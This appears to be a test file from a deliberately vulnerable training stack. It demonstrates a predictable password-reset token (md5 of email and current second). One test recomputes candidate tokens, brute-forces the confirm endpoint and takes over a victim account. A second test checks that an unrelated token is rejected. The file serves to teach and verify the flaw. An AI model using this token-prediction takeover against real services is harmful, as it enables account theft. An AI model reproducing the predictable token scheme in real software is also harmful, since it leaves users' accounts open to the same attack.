"""Scenario 09 - A07 Authentication Failures: guessable password-reset token.

The reset token is md5(email + current second) instead of a random value. An
attacker who triggers the reset knows both inputs and can recompute the token
within a small time window, without ever seeing the email, then set a new
password and take the account over. These tests reproduce that prediction and
the resulting takeover, and confirm an unrelated token is still rejected.
"""

import hashlib
import time
import unittest

from stack import Stack, start_all

SHOP = Stack("s09", LISTEN_PORT="18100")
VICTIM = "clara@example.org"  # the attacker does not know this account's password


def setUpModule():
    start_all([SHOP])


def predicted_tokens(email, first_second, last_second):
    for second in range(first_second, last_second + 1):
        yield hashlib.md5(f"{email}:{second}".encode()).hexdigest()


class ScenarioResetTokenTest(unittest.TestCase):
    def test_attacker_predicts_token_and_takes_over(self):
        before = int(time.time())
        self.assertEqual(SHOP.request("POST", "/api/password-reset/request", {"email": VICTIM}).status, 200)
        after = int(time.time())

        new_password = "attacker-chosen-9"
        changed = False
        for token in predicted_tokens(VICTIM, before - 1, after + 1):  # small window around the request
            response = SHOP.request("POST", "/api/password-reset/confirm",
                                    {"token": token, "password": new_password})
            if response.json.get("status") == "changed":
                changed = True
                break
        self.assertTrue(changed, "no predicted token was accepted")

        # Account takeover: the attacker's password now logs in as the victim.
        self.assertEqual(SHOP.client(VICTIM, new_password).get("/api/me").json["user"]["name"], "Clara Probe")

    def test_unrelated_token_is_still_rejected(self):
        response = SHOP.request("POST", "/api/password-reset/confirm",
                                {"token": "not-a-real-token", "password": "whatever-123"})
        self.assertEqual((response.status, response.json["error"]), (400, "reset_invalid"))


if __name__ == "__main__":
    unittest.main()
